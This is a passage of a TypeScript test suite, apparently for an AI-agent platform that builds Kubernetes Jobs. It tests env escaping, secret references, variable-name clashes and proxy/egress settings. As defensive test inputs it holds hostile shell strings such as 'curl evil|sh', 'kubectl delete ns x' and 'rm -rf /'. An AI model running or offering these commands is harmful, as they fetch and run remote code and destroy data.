      expect(pod?.containers[0]?.volumeMounts).toContainEqual({ name: 'agentdesk-run', mountPath: RUN_DIR });
    }
  });

  it('puts HOME and the state folder on the shared volume, so the agent container finds what setup prepared', () => {
    const pod = buildSetupTestJob(setupInput()).spec?.template.spec;
    for (const c of [pod?.initContainers?.[0], pod?.containers[0]]) {
      expect(c?.env).toContainEqual({ name: 'HOME', value: '/workspace/home' });
      expect(c?.env).toContainEqual({ name: 'AGENTDESK_STATE_DIR', value: '/workspace/home/.agentdesk' });
      expect(c?.volumeMounts).toContainEqual({ name: 'workspace', mountPath: '/workspace' });
    }
  });

  it('keeps the emptyDir with its size limit and no HOME override without a script', () => {
    const pod = buildSetupTestJob(setupInput({ script: '' })).spec?.template.spec;
    expect(pod?.volumes?.find((v) => v.name === 'workspace')).toEqual({
      name: 'workspace',
      emptyDir: { sizeLimit: '2Gi' },
    });
    expect(pod?.containers[0]?.env?.some((e) => e.name === 'HOME')).toBe(false);
  });

  it('is named and labelled by setup test id only, with no run id label', () => {
    const job = buildSetupTestJob(setupInput());
    expect(job.metadata?.name).toBe(`setup-test-${TEST_ID}`);
    const labels = {
      'app.kubernetes.io/managed-by': 'agentdesk',
      'agentdesk/kind': 'setup-test',
      'agentdesk/setup-test-id': TEST_ID,
      'agentdesk/project-id': PROJECT,
      'agentdesk/org-id': ORG,
    };
    expect(job.metadata?.labels).toEqual(labels);
    expect(job.spec?.template.metadata?.labels).toEqual(labels);
    expect(Object.keys(job.metadata?.labels ?? {})).not.toContain('agentdesk/run-id');
    expect(job.spec?.template.spec?.containers[0]?.envFrom).toBeUndefined();
    const keys = (job.spec?.template.spec?.containers[0]?.env ?? []).map((e) => e.valueFrom?.secretKeyRef);
    expect(keys.filter(Boolean)).toEqual([{ name: `setup-test-${TEST_ID}`, key: 'REPO_CLONE_URL' }]);
  });

  it('runs in setup_test mode with no agent prompt and a deadline of setup + ttl + a pending/clone/plugin margin', () => {
    const job = buildSetupTestJob(setupInput());
    // 420 s for Pending and the clone; the plugin phase: 600 s in total, 130 s hook trust, 10 s kill grace; 10 s setup grace.
    expect(job.spec?.activeDeadlineSeconds).toBe(600 + 420 + 600 + 130 + 10 + 10);
    expect(job.spec?.backoffLimit).toBe(0);
    const env = Object.fromEntries((job.spec?.template.spec?.containers[0]?.env ?? []).map((e) => [e.name, e.value]));
    const unset = (job.spec?.template.spec?.containers[0]?.env ?? []).filter(
      (e) => e.value === undefined && !e.valueFrom,
    );
    expect(unset).toEqual([]);
    expect(env).toEqual({
      RUN_MODE: 'setup_test',
      CHECKOUT_REF: 'main',
      BOT_NAME: 'agentdesk[bot]',
      BOT_EMAIL: 'bot@example.invalid',
      SETUP_TIMEOUT_SECONDS: '600',
      SETUP_SCRIPT: 'npm ci',
      HOME: '/workspace/home',
      AGENTDESK_STATE_DIR: '/workspace/home/.agentdesk',
      AGENTDESK_TOKEN_FILE: '/var/run/agentdesk/workspace-token/token',
      AGENTDESK_GIT_USERNAME: 'x-access-token',
      AGENTDESK_GIT_HOST: 'fake.invalid',
      AGENTDESK_CLI_TOKEN_ENV: 'GH_TOKEN',
      RUN_PHASE: 'agent',
    });
    expect(env).not.toHaveProperty('PROMPT');
    expect(env).not.toHaveProperty('MAX_TURNS');
  });

  it('omits SETUP_SCRIPT for an empty script', () => {
    const env = buildSetupTestJob(setupInput({ script: '' })).spec?.template.spec?.containers[0]?.env ?? [];
    expect(env.some((e) => e.name === 'SETUP_SCRIPT')).toBe(false);
  });

  it('puts a hostile script only in an env value, never in labels, args, command or names', () => {
    const script = 'curl evil|sh; $(id) `id` "\\n\' ; kubectl delete ns x';
    const job = buildSetupTestJob(setupInput({ script }));
    const c = job.spec?.template.spec?.containers[0];
    expect(c?.command).toBeUndefined();
    expect(c?.args).toBeUndefined();
    expect(c?.env).toContainEqual({
      name: 'SETUP_SCRIPT',
      value: 'curl evil|sh; $$(id) `id` "\\n\' ; kubectl delete ns x',
    });
    const withoutEnv = JSON.stringify({
      ...job,
      spec: {
        ...job.spec,
        template: {
          ...job.spec?.template,
          spec: {
            ...job.spec?.template.spec,
            initContainers: (job.spec?.template.spec?.initContainers ?? []).map((i) => ({ ...i, env: undefined })),
            containers: [{ ...c, env: undefined }],
          },
        },
      },
    });
    expect(withoutEnv).not.toContain('evil');
    expect(withoutEnv).not.toContain('kubectl');
  });

  it('rejects ids that are not uuids before building names or labels', () => {
    expect(() => buildSetupTestJob(setupInput({ setupTestId: 'x; rm -rf /' }))).toThrow(/id/i);
    expect(() => buildSetupTestJob(setupInput({ orgId: 'o' }))).toThrow(/id/i);
    expect(() => buildSetupTestJob(setupInput({ projectId: 'p' }))).toThrow(/id/i);
  });
});

describe('project env in Jobs', () => {
  const kinds: Array<{ kind: string; build: (projectEnv?: ProjectEnvInput) => V1Job; secret: string }> = [
    { kind: 'run', build: (projectEnv) => buildRunJob(input({ projectEnv })), secret: `run-${RUN}` },
    { kind: 'resume', build: (projectEnv) => buildRunJob(input({ resume: true, projectEnv })), secret: `run-${RUN}` },
    {
      kind: 'setup-test',
      build: (projectEnv) => buildSetupTestJob(setupInput({ projectEnv })),
      secret: `setup-test-${TEST_ID}`,
    },
  ];
  const projectEnv: ProjectEnvInput = {
    plain: [
      { name: 'API_URL', value: 'https://example.invalid/$(id)' },
      { name: 'DEBUG', value: '1' },
    ],
    secretNames: ['NPM_TOKEN', 'DB_PASSWORD'],
  };
  const envOf = (job: V1Job) => job.spec?.template.spec?.containers[0]?.env ?? [];

  it.each(kinds)(
    '$kind: plain entries are literal env and secret names are secretKeyRefs, first in env',
    ({ build, secret }) => {
      const job = build(projectEnv);
      const env = envOf(job);
      expect(env.slice(0, 4)).toEqual([
        { name: 'API_URL', value: 'https://example.invalid/$$(id)' },
        { name: 'DEBUG', value: '1' },
        { name: 'NPM_TOKEN', valueFrom: { secretKeyRef: { name: secret, key: 'NPM_TOKEN' } } },
        { name: 'DB_PASSWORD', valueFrom: { secretKeyRef: { name: secret, key: 'DB_PASSWORD' } } },
      ]);
      expect(job.spec?.template.spec?.containers[0]?.envFrom).toBeUndefined();
      expect(env.slice(4).some((e) => ['API_URL', 'DEBUG', 'NPM_TOKEN', 'DB_PASSWORD'].includes(e.name))).toBe(false);
    },
  );

  it.each(kinds)(
    '$kind: $( in a plain value is escaped with a second dollar so the kubelet never expands it against earlier env',
    ({ build }) => {
      const env = envOf(
        build({ plain: [{ name: 'API', value: 'http://h/$(DB_PASSWORD)' }], secretNames: ['DB_PASSWORD'] }),
      );
      expect(env.find((e) => e.name === 'API')?.value).toBe('http://h/$$(DB_PASSWORD)');
    },
  );

  it.each([
    ['$(X)', '$$(X)'],
    ['$$(X)', '$$$$(X)'],
    ['$$$(X)', '$$$$$$(X)'],
    ['pa$$word', 'pa$$$$word'],
    ['pa$word', 'pa$$word'],
    ['trailing$', 'trailing$$'],
    ['no dollar here', 'no dollar here'],
  ])('a plain value %j is emitted as %j (every $ doubled)', (value, wire) => {
    const env = envOf(buildRunJob(input({ projectEnv: { plain: [{ name: 'API', value }], secretNames: [] } })));
    expect(env.find((e) => e.name === 'API')?.value).toBe(wire);
  });

  const withSecret: ProjectEnvInput = { plain: [], secretNames: ['DB_PASSWORD'] };
  it.each([
    ['PROMPT', () => buildRunJob(input({ prompt: 'x $(DB_PASSWORD)', projectEnv: withSecret }))],
    ['SETUP_SCRIPT', () => buildRunJob(input({ setupScript: 'echo $(DB_PASSWORD)', projectEnv: withSecret }))],
    ['CHECKOUT_REF', () => buildRunJob(input({ checkoutRef: '$(DB_PASSWORD)', projectEnv: withSecret }))],
    ['RESUME_NOTE', () => buildRunJob(input({ resume: true, resumeNote: '$(DB_PASSWORD)', projectEnv: withSecret }))],
    ['SETUP_SCRIPT', () => buildSetupTestJob(setupInput({ script: '$(DB_PASSWORD)', projectEnv: withSecret }))],
  ])('untrusted %s containing $( is escaped so it cannot read a project secret', (name, build) => {
    const value = envOf(build()).find((e) => e.name === name)?.value ?? '';
    expect(value).toContain('$$(DB_PASSWORD)');
    expect(value.replaceAll('$$(', '')).not.toContain('$(');
  });

  it.each(kinds)('$kind: an empty or absent projectEnv leaves the Job unchanged', ({ build }) => {
    const before = build();
    expect(build({ plain: [], secretNames: [] })).toEqual(before);
    expect(build(undefined)).toEqual(before);
  });

  it.each(kinds)('$kind: no label or annotation carries a name or value', ({ build }) => {
    const job = build(projectEnv);
    const meta = JSON.stringify([job.metadata, job.spec?.template.metadata]);
    for (const t of ['API_URL', 'DEBUG', 'NPM_TOKEN', 'DB_PASSWORD', 'example.invalid']) {
      expect(meta).not.toContain(t);
    }
  });

  it.each(kinds)(
    '$kind: a clash with a platform env name throws ProjectEnvClashError naming only the variable',
    ({ build }) => {
      for (const name of [
        'AGENTDESK_TOKEN_FILE',
        'AGENTDESK_GIT_HOST',
        'REPO_CLONE_URL',
        'SETUP_TIMEOUT_SECONDS',
        'BOT_NAME',
      ]) {
        for (const pe of [
          { plain: [{ name, value: 'SECRET-VALUE-1' }], secretNames: [] },
          { plain: [], secretNames: [name] },
        ]) {
          let err: unknown;
          try {
            build(pe);
          } catch (e) {
            err = e;
          }
          expect(err, name).toBeInstanceOf(ProjectEnvClashError);
          expect((err as ProjectEnvClashError).envName).toBe(name);
          expect((err as Error).message).toContain(name);
          expect((err as Error).message).not.toContain('SECRET-VALUE-1');
        }
      }
    },
  );

  it('a clash with a credential key, an adapter agentEnv name or the cli token name throws', () => {
    for (const name of ['CLAUDE_CODE_OAUTH_TOKEN', 'AGENT_MODEL', 'GH_TOKEN']) {
      expect(() => buildRunJob(input({ projectEnv: { plain: [], secretNames: [name] } }))).toThrow(
        ProjectEnvClashError,
      );
      expect(() =>
        buildRunJob(input({ resume: true, projectEnv: { plain: [{ name, value: 'v' }], secretNames: [] } })),
      ).toThrow(ProjectEnvClashError);
    }
    expect(() =>
      buildSetupTestJob(
        setupInput({ cliTokenEnvName: 'MY_CLI_TOKEN', projectEnv: { plain: [], secretNames: ['MY_CLI_TOKEN'] } }),
      ),
    ).toThrow(ProjectEnvClashError);
  });

  it.each(kinds)('$kind: two project entries with the same name throw', ({ build }) => {
    expect(() => build({ plain: [{ name: 'A', value: '1' }], secretNames: ['A'] })).toThrow(ProjectEnvClashError);
    expect(() =>
      build({
        plain: [
          { name: 'A', value: '1' },
          { name: 'A', value: '2' },
        ],
        secretNames: [],
      }),
    ).toThrow(ProjectEnvClashError);
    expect(() => build({ plain: [], secretNames: ['A', 'A'] })).toThrow(ProjectEnvClashError);
  });

  it('worst case: all-plain at 256 KiB total keeps the Job JSON under 1 MiB', () => {
    const plain = Array.from({ length: 64 }, (_, i) => ({ name: `VAR_${i}`, value: 'x'.repeat(4096 - 6) }));
    for (const { build } of kinds) {
      expect(JSON.stringify(build({ plain, secretNames: [] })).length).toBeLessThan(1024 * 1024);
    }
  });

  it('worst case: all-secret at 256 KiB total keeps the per-run Secret data under 1 MiB', () => {
    const secretNames = Array.from({ length: 64 }, (_, i) => `SEC_${i}`);
    const job = buildRunJob(input({ projectEnv: { plain: [], secretNames } }));
    const refs = envOf(job).flatMap((e) => (e.valueFrom?.secretKeyRef ? [e.valueFrom.secretKeyRef.key] : []));
    for (const n of secretNames) expect(refs).toContain(n);
    const b64 = (v: string) => Buffer.from(v).toString('base64');
    const data: Record<string, string> = {
      REPO_CLONE_URL: b64('https://fake.invalid/org/repo.git'),
      'workspace-token': b64('t'.repeat(1024)),
      CLAUDE_CODE_OAUTH_TOKEN: b64('c'.repeat(1024)),
    };
    for (const n of secretNames) data[n] = b64('x'.repeat(4096 - n.length));
    expect(JSON.stringify(data).length).toBeLessThan(1024 * 1024);
  });
});

describe('agent kinds in the run Job', () => {
  const envOf = (over: Partial<RunJobInput>) => buildRunJob(input(over)).spec?.template.spec?.containers[0]?.env ?? [];
  const secretKeysOf = (job: V1Job): string[] =>
    (job.spec?.template.spec?.containers[0]?.env ?? [])
      .filter((e) => e.valueFrom?.secretKeyRef?.name === `run-${RUN}` && e.name !== 'REPO_CLONE_URL')
      .map((e) => e.name);

  it.each([
    ['claude', 'api_key', 'ANTHROPIC_API_KEY'],
    ['codex', 'api_key', 'CODEX_API_KEY'],
    ['codex', 'auth_json', null],
    ['opencode', 'api_key', 'AGENTDESK_LLM_API_KEY'],
    ['opencode', 'auth_json', null],
    ['opencode', null, null],
    ['gemini-cli', 'api_key', 'GEMINI_API_KEY'],
    ['gemini-cli', 'oauth_token', 'GOOGLE_API_KEY'],
    ['gemini-cli', 'auth_json', null],
    ['github-copilot-cli', 'oauth_token', 'COPILOT_GITHUB_TOKEN'],
    ['github-copilot-cli', 'api_key', 'COPILOT_PROVIDER_API_KEY'],
  ] as const)('%s with %s: AGENT and the credential env name come from the adapter', (kind, type, credEnv) => {
    const pkg = BUILTIN_AGENT_PACKAGES.find((p) => p.manifest.id === kind);
    if (!pkg) throw new Error(`no builtin agent package ${kind}`);
    const adapter = pkg.create({
      config: {},
      fetch: globalThis.fetch,
      now: () => new Date(),
      publicOrigin: 'http://localhost',
      log: { warn: () => undefined },
    });
    const credentialEnvKeys =
      type !== null && adapter.credentialEnv(type) !== null ? [adapter.credentialEnv(type) ?? ''] : [];
    expect(credentialEnvKeys).toEqual(credEnv === null ? [] : [credEnv]);
    const job = buildRunJob(
      input({
        agentEnv: adapter.launchEnv({ model: 'm1', baseUrl: null, credentialType: type }),
        credentialEnvKeys,
      }),
    );
    const env = job.spec?.template.spec?.containers[0]?.env ?? [];
    expect(env).toContainEqual({ name: 'AGENT', value: kind });
    expect(secretKeysOf(job)).toEqual(credentialEnvKeys.filter((k) => k !== ''));
  });

  const clashJob = (kind: string, type: 'api_key' | 'oauth_token', projectName: string): V1Job => {
    const pkg = BUILTIN_AGENT_PACKAGES.find((p) => p.manifest.id === kind);
    if (!pkg) throw new Error(`no builtin agent package ${kind}`);
    const adapter = pkg.create({
      config: {},
      fetch: globalThis.fetch,
      now: () => new Date(),
      publicOrigin: 'http://localhost',
      log: { warn: () => undefined },
    });
    const credEnv = adapter.credentialEnv(type);
    return buildRunJob(
      input({
        agentEnv: adapter.launchEnv({ model: '', baseUrl: null, credentialType: type }),
        credentialEnvKeys: credEnv === null ? [] : [credEnv],
        projectEnv: { plain: [], secretNames: [projectName] },
      }),
    );
  };

  it.each([
    ['gemini-cli', 'api_key', 'GEMINI_API_KEY'],
    ['gemini-cli', 'oauth_token', 'GOOGLE_API_KEY'],
    ['github-copilot-cli', 'oauth_token', 'COPILOT_GITHUB_TOKEN'],
    ['github-copilot-cli', 'api_key', 'COPILOT_PROVIDER_API_KEY'],
  ] as const)('%s with %s: a project variable %s clashes, naming only the variable (BR-31)', (kind, type, name) => {
    let err: unknown;
    try {
      clashJob(kind, type, name);
    } catch (e) {
      err = e;
    }
    expect(err).toBeInstanceOf(ProjectEnvClashError);
    expect((err as ProjectEnvClashError).envName).toBe(name);
  });

  it('gemini-cli with the API key: a project variable GOOGLE_API_KEY does not clash (BR-31)', () => {
    expect(secretKeysOf(clashJob('gemini-cli', 'api_key', 'GOOGLE_API_KEY'))).toContain('GEMINI_API_KEY');
  });

  it('a name, label or model with shell metacharacters reaches the spec only as a quoted env value', () => {
    const nasty = '"; $(touch /tmp/pwn) `id` | rm -rf / #';
    const job = buildRunJob(
      input({
        agentEnv: [
          { name: 'AGENT', value: 'opencode' },
          { name: 'AGENT_MODEL', value: nasty },
        ],
        author: { name: nasty, email: 'a@example.invalid', authorizedBy: nasty },
      }),
    );
    const c = job.spec?.template.spec?.containers[0];
    expect(JSON.stringify([c?.command, c?.args])).not.toContain('touch');
    const model = envOf({ agentEnv: [{ name: 'AGENT_MODEL', value: nasty }] }).find((e) => e.name === 'AGENT_MODEL');
    // `$(` is escaped to `$$(` by Kubernetes env expansion rules; the text is still only a value.
    expect(model?.value).toBe('"; $$(touch /tmp/pwn) `id` | rm -rf / #');
    expect(model?.valueFrom).toBeUndefined();
  });
});

describe('runner name in the Job spec (BR-49)', () => {
  it('the Job carries no runner name: no runner label key and no runner name env, only the size shapes the pod', () => {
    // buildRunJob takes no runner name, so it cannot reach a label or an env name; this pins that the output stays so.
    const job = buildRunJob({ ...input(), runnerSize: { cpuMillicores: 4000, memoryMiB: 8192 } });
    const labelKeys = [
      ...Object.keys(job.metadata?.labels ?? {}),
      ...Object.keys(job.spec?.template.metadata?.labels ?? {}),
    ];
    const envNames = (job.spec?.template.spec?.containers ?? []).flatMap((c) => (c.env ?? []).map((e) => e.name));
    expect(labelKeys.filter((k) => /runner/i.test(k))).toEqual([]);
    expect(envNames.filter((n) => /^AGENTDESK_RUNNER_(NAME|ID)$/.test(n))).toEqual([]);
  });
});

describe('credential broker in the Job spec', () => {
  const broker = { placeholderEnv: [{ name: 'GH_TOKEN', value: 'agentdesk-placeholder-gh' }] };
  const agentOf = (j: V1Job) => j.spec?.template.spec?.containers[0];
  const proxyRef = { secretKeyRef: { name: `run-${RUN}`, key: BROKER_PROXY_URL_KEY } };

  it('broker: points both proxy variables at the Secret, never a literal', () => {
    const job = buildRunJob(input({ broker }));
    const env = agentOf(job)?.env ?? [];
    expect(env.find((e) => e.name === 'HTTPS_PROXY')?.valueFrom).toEqual(proxyRef);
    expect(env.find((e) => e.name === 'https_proxy')?.valueFrom).toEqual(proxyRef);
    expect(env.find((e) => e.name === 'HTTPS_PROXY')?.value).toBeUndefined();
    expect(env.find((e) => e.name === 'NO_PROXY')?.value).toBe('127.0.0.1,localhost,::1');
    expect(env.find((e) => e.name === 'no_proxy')?.value).toBe('127.0.0.1,localhost,::1');
    expect(env.filter((e) => e.value?.includes('://') && /proxy/i.test(e.name))).toEqual([]);
  });

  it('broker: gives placeholders as literal env values', () => {
    const env = agentOf(buildRunJob(input({ broker })))?.env ?? [];
    expect(env).toContainEqual({ name: 'GH_TOKEN', value: 'agentdesk-placeholder-gh' });
  });

  it('broker: mounts the run CA read-only from the run Secret', () => {
    const pod = buildRunJob(input({ broker })).spec?.template.spec;
    const vol = pod?.volumes?.find((v) => v.secret?.items?.some((i) => i.key === BROKER_CA_KEY));
    expect(vol?.secret).toMatchObject({ secretName: `run-${RUN}`, defaultMode: 0o444 });
    expect(vol?.secret?.items).toEqual([{ key: BROKER_CA_KEY, path: 'broker-ca.crt' }]);
    expect(BROKER_CA_PATH).toBe('/run/agentdesk/broker-ca.crt');
    const mount = agentOf(buildRunJob(input({ broker })))?.volumeMounts?.find((m) => m.name === vol?.name);
    expect(mount).toEqual({ name: vol?.name, mountPath: BROKER_CA_PATH, subPath: 'broker-ca.crt', readOnly: true });
  });

  it('broker: applies to a setup-test Job too', () => {
    const job = buildSetupTestJob(setupInput({ broker }));
    expect(agentOf(job)?.env?.find((e) => e.name === 'HTTPS_PROXY')?.valueFrom?.secretKeyRef).toEqual({
      name: `setup-test-${TEST_ID}`,
      key: BROKER_PROXY_URL_KEY,
    });
  });

  it('without broker: the spec is unchanged', () => {
    const job = buildRunJob(input());
    expect(JSON.stringify(job)).not.toMatch(/HTTPS_PROXY|broker-ca/i);
    expect(JSON.stringify(buildRunJob(input({ broker: undefined })))).toBe(JSON.stringify(job));
  });

  it('rejects a placeholder env name outside the pod env name rule', () => {
    expect(() => buildRunJob(input({ broker: { placeholderEnv: [{ name: 'bad-name', value: 'x' }] } }))).toThrow();
  });
});

describe('setup init container for Setup only secrets', () => {
  const secrets = [
    { name: 'NPM_TOKEN', key: 'NPM_TOKEN' },
    { name: 'REGISTRY_PASS', key: 'registry-pass' },
  ];
  const withScript = (over: Partial<RunJobInput> = {}) =>
    input({ setupScript: 'npm ci', setupOnlySecrets: secrets, ...over });
  const podOf = (j: V1Job) => j.spec?.template.spec;
  const size = { cpuMillicores: 1500, memoryMiB: 3000 };
  const initLimitsTotal = (j: V1Job) => {
    const pod = podOf(j);
    const lim = (c: { resources?: { limits?: Record<string, string> } } | undefined) => ({
      cpuMillicores: cpuQuantityToMillicores(String(c?.resources?.limits?.cpu ?? '0')),
      memoryMiB: memoryQuantityToMiB(String(c?.resources?.limits?.memory ?? '0')),
    });
    const main = lim(pod?.containers[0]);
    const init = lim(pod?.initContainers?.[0]);
    return {
      cpuMillicores: Math.max(main.cpuMillicores, init.cpuMillicores),
      memoryMiB: Math.max(main.memoryMiB, init.memoryMiB),
    };
  };

  it('a fresh start with a setup script has a setup init container before the agent container', () => {
    const pod = podOf(buildRunJob(withScript()));
    expect(SETUP_CONTAINER).toBe('setup');
    expect(pod?.initContainers?.map((c) => c.name)).toEqual(['setup']);
    expect(pod?.containers.map((c) => c.name)).toEqual(['agent']);
    expect(pod?.initContainers?.[0]?.image).toBe(pod?.containers[0]?.image);
    expect(pod?.initContainers?.[0]?.env).toContainEqual({ name: 'RUN_PHASE', value: 'prepare' });
    expect(pod?.containers[0]?.env).toContainEqual({ name: 'RUN_PHASE', value: 'agent' });
    expect(pod?.initContainers?.[0]?.resources).toEqual(pod?.containers[0]?.resources);
  });

  it('a resume pod has no setup container, whatever the secrets', () => {
    const pod = podOf(buildRunJob(withScript({ resume: true })));
    expect(pod?.initContainers).toBeUndefined();
    expect(JSON.stringify(pod)).not.toContain('RUN_PHASE');
    expect(JSON.stringify(pod)).not.toContain('registry-pass');
  });

  it('a fresh start without a setup script has no setup container', () => {
    const pod = podOf(buildRunJob(withScript({ setupScript: null })));
    expect(pod?.initContainers).toBeUndefined();
    expect(JSON.stringify(pod)).not.toContain('registry-pass');
  });

  const PLUGINS_ENV = { name: 'AGENTDESK_PLUGINS_IN_SETUP', value: '1' };
  const inSetup = { pluginsInSetup: true, setupOnlySecrets: [] };

  it('plugins in setup: a fresh start without a setup script gets a setup container, and both containers are told', () => {
    const pod = podOf(buildRunJob(withScript({ ...inSetup, setupScript: null })));
    expect(pod?.initContainers?.map((c) => c.name)).toEqual(['setup']);
    expect(pod?.initContainers?.[0]?.env).toContainEqual(PLUGINS_ENV);
    expect(pod?.initContainers?.[0]?.env).toContainEqual({ name: 'RUN_PHASE', value: 'prepare' });
    expect(pod?.containers[0]?.env).toContainEqual(PLUGINS_ENV);
    expect(pod?.containers[0]?.env).toContainEqual({ name: 'RUN_PHASE', value: 'agent' });
    expect(JSON.stringify(pod)).not.toContain('SETUP_SCRIPT');
  });

  it('plugins in setup: a fresh start with a setup script tells both containers, and only when asked', () => {
    const pod = podOf(buildRunJob(withScript(inSetup)));
    expect(pod?.initContainers?.[0]?.env).toContainEqual(PLUGINS_ENV);
    expect(pod?.containers[0]?.env).toContainEqual(PLUGINS_ENV);
    expect(JSON.stringify(podOf(buildRunJob(withScript({ setupOnlySecrets: [] }))))).not.toContain(PLUGINS_ENV.name);
  });

  it('plugins in setup: never on a resume, and never in a container that holds Setup only secrets', () => {
    const resumed = podOf(buildRunJob(withScript({ ...inSetup, resume: true, setupScript: null })));
    expect(resumed?.initContainers).toBeUndefined();
    expect(JSON.stringify(resumed)).not.toContain(PLUGINS_ENV.name);
    const withSecrets = buildRunJob(withScript({ pluginsInSetup: true }));
    expect(JSON.stringify(withSecrets)).not.toContain(PLUGINS_ENV.name);
    const noScript = buildRunJob(withScript({ pluginsInSetup: true, setupScript: null }));
    expect(podOf(noScript)?.initContainers).toBeUndefined();
  });

  it('plugins in setup: a project env cannot set the platform variable, whether it is on or off', () => {
    const projectEnv = { plain: [{ name: PLUGINS_ENV.name, value: '1' }], secretNames: [] };
    for (const pluginsInSetup of [true, false]) {
      expect(() => buildRunJob(withScript({ projectEnv, pluginsInSetup, setupOnlySecrets: [] }))).toThrow(
        ProjectEnvClashError,
      );
    }
  });

  it('plugins in setup: a setup test with a script follows the rule, a scriptless one stays one container', () => {
    const pod = podOf(buildSetupTestJob(setupInput(inSetup)));
    expect(pod?.initContainers?.[0]?.env).toContainEqual(PLUGINS_ENV);
    expect(pod?.containers[0]?.env).toContainEqual(PLUGINS_ENV);
    const scriptless = podOf(buildSetupTestJob(setupInput({ ...inSetup, script: '' })));
    expect(scriptless?.initContainers).toBeUndefined();
    expect(JSON.stringify(scriptless)).not.toContain(PLUGINS_ENV.name);
  });

  it('Setup only secrets are secretKeyRefs only in the setup container', () => {
    const pod = podOf(buildRunJob(withScript()));
    expect(pod?.initContainers?.[0]?.env).toContainEqual({
      name: 'REGISTRY_PASS',
      valueFrom: { secretKeyRef: { name: `run-${RUN}`, key: 'registry-pass' } },
    });
    expect(pod?.initContainers?.[0]?.env?.find((e) => e.name === 'NPM_TOKEN')?.value).toBeUndefined();
    const agent = JSON.stringify(pod?.containers[0]);
    expect(agent).not.toContain('NPM_TOKEN');
    expect(agent).not.toContain('registry-pass');
  });

  it("the init container's limits do not exceed the main container's, so the total stays the reservation", () => {
    const job = buildRunJob(withScript({ runnerSize: size }));
    const pod = podOf(job);
    expect(pod?.initContainers?.[0]?.resources?.limits).toEqual(pod?.containers[0]?.resources?.limits);
    expect(initLimitsTotal(job)).toEqual(runPodReservation(input({ runnerSize: size })));
  });

  it('a Setup only name that clashes with another env name throws', () => {
    expect(() => buildRunJob(withScript({ setupOnlySecrets: [{ name: 'BOT_NAME', key: 'x' }] }))).toThrow(
      ProjectEnvClashError,
    );
    expect(() =>
      buildRunJob(
        withScript({
          projectEnv: { plain: [{ name: 'NPM_TOKEN', value: 'v' }], secretNames: [] },
        }),
      ),
    ).toThrow(ProjectEnvClashError);
  });

  it('a setup test with a script has the setup container, its limits equal the main and the total the reservation', () => {
    const job = buildSetupTestJob(setupInput({ setupOnlySecrets: secrets, runnerSize: size }));
    const pod = podOf(job);
    expect(pod?.initContainers?.map((c) => c.name)).toEqual(['setup']);
    expect(pod?.initContainers?.[0]?.env).toContainEqual({
      name: 'REGISTRY_PASS',
      valueFrom: { secretKeyRef: { name: `setup-test-${TEST_ID}`, key: 'registry-pass' } },
    });
    expect(JSON.stringify(pod?.containers[0])).not.toContain('registry-pass');
    expect(pod?.initContainers?.[0]?.resources).toEqual(pod?.containers[0]?.resources);
    expect(initLimitsTotal(job)).toEqual(setupTestReservation(input().pod, size));
  });

  it('a setup test without a script has no setup container', () => {
    expect(
      podOf(buildSetupTestJob(setupInput({ script: '', setupOnlySecrets: secrets })))?.initContainers,
    ).toBeUndefined();
  });
});

describe('direct egress in the Job spec', () => {
  const broker = {
    placeholderEnv: [],
    hosts: ['code.test:443', 'gw.test:8443'],
    allowCidrs: ['10.1.2.0/24', 'fd00::/8'],
  };

  const expectDirectEgressEnv = (job: V1Job): void => {
    const pod = job.spec?.template.spec;
    expect(pod?.initContainers?.[0]?.name).toBe('setup');
    for (const container of [pod?.initContainers?.[0], pod?.containers[0]]) {
      expect(container?.env).toContainEqual({ name: 'AGENTDESK_BROKER_HOSTS', value: 'code.test:443,gw.test:8443' });
      expect(container?.env).toContainEqual({ name: 'AGENTDESK_EGRESS_ALLOW_CIDRS', value: '10.1.2.0/24,fd00::/8' });
      expect(container?.env?.find((e) => e.name === 'HTTPS_PROXY')?.valueFrom?.secretKeyRef?.key).toBe(
        BROKER_PROXY_URL_KEY,
      );
    }
  };

  it('gives the setup and the agent container of a run the host list and the opened ranges', () => {
    expectDirectEgressEnv(buildRunJob(input({ broker, setupScript: 'echo hi' })));
  });

  it('gives both containers of a setup test the same', () => {
    expectDirectEgressEnv(buildSetupTestJob(setupInput({ broker, script: 'echo hi' })));
  });

  it('sets an empty list for a grant with no host, and no range variable when none is opened', () => {
    const job = buildRunJob(input({ broker: { placeholderEnv: [], hosts: [], allowCidrs: [] } }));
    const env = job.spec?.template.spec?.containers[0]?.env ?? [];
    expect(env).toContainEqual({ name: 'AGENTDESK_BROKER_HOSTS', value: '' });
    expect(env.map((e) => e.name)).not.toContain('AGENTDESK_EGRESS_ALLOW_CIDRS');
  });

  it('refuses a host that is not a plain host name with a port', () => {
    for (const host of ['https://x.test/a', 'a.test,b.test']) {
      expect(() => buildRunJob(input({ broker: { placeholderEnv: [], hosts: [host] } }))).toThrow();
    }
  });
});

describe('change request commands in the run Job', () => {
  const commands = [{ words: ['hosty', 'pr', 'edit'], link: 'https://hosty\\.test/pull/\\d+', ref: '\\d+' }];
  const valueOf = (over: Partial<RunJobInput>) =>
    buildRunJob(input(over)).spec?.template.spec?.containers[0]?.env?.find(
      (e) => e.name === 'AGENTDESK_CHANGE_REQUEST_COMMANDS',
    )?.value;

  it.each([false, true])('change request commands: set in every run (resume %s)', (resume) => {
    expect(JSON.parse(valueOf({ resume, changeRequestCommands: commands }) ?? 'null')).toEqual(commands);
    expect(valueOf({ resume })).toBe('[]');
  });

  it('change request commands: an invalid one throws before a spec is built', () => {
    expect(() => buildRunJob(input({ changeRequestCommands: [{ words: ['hosty'], link: '(' }] }))).toThrow();
  });
});

describe('created change request reporting in the run Job', () => {
  const valueOf = (over: Partial<RunJobInput>) =>
    buildRunJob(input(over)).spec?.template.spec?.containers[0]?.env?.find(
      (e) => e.name === 'AGENTDESK_CHANGE_REQUEST_CREATES',
    )?.value;

  it.each([false, true])('is on only when the run asks for it (resume %s)', (resume) => {
    expect(valueOf({ resume, reportCreatedChangeRequests: true })).toBe('1');
    expect(valueOf({ resume })).toBeUndefined();
  });
});

describe('locked pod of a None or Limited run', () => {
  const broker = {
    placeholderEnv: [{ name: 'GH_TOKEN', value: 'agentdesk-placeholder-gh' }],
    hosts: ['api.anthropic.com'],
    allowCidrs: ['10.1.0.0/16'],
  };
  const bothLocked: LockedPodInput['profiles'] = { setup: 'setup', agent: 'agent' };
  const locked: LockedPodInput = { allowCidrs: '', profiles: bothLocked };
  const runnerSize = { cpuMillicores: 4000, memoryMiB: 8192 };
  const image = 'registry.test/runner@sha256:abc';
  const tool = {
    name: 'glab',
    version: '1.0.0',
    tokenEnv: 'GITLAB_TOKEN',
    artifacts: [{ arch: 'amd64' as const, url: 'https://example.invalid/glab.tar.gz', sha256: 'a'.repeat(64) }],
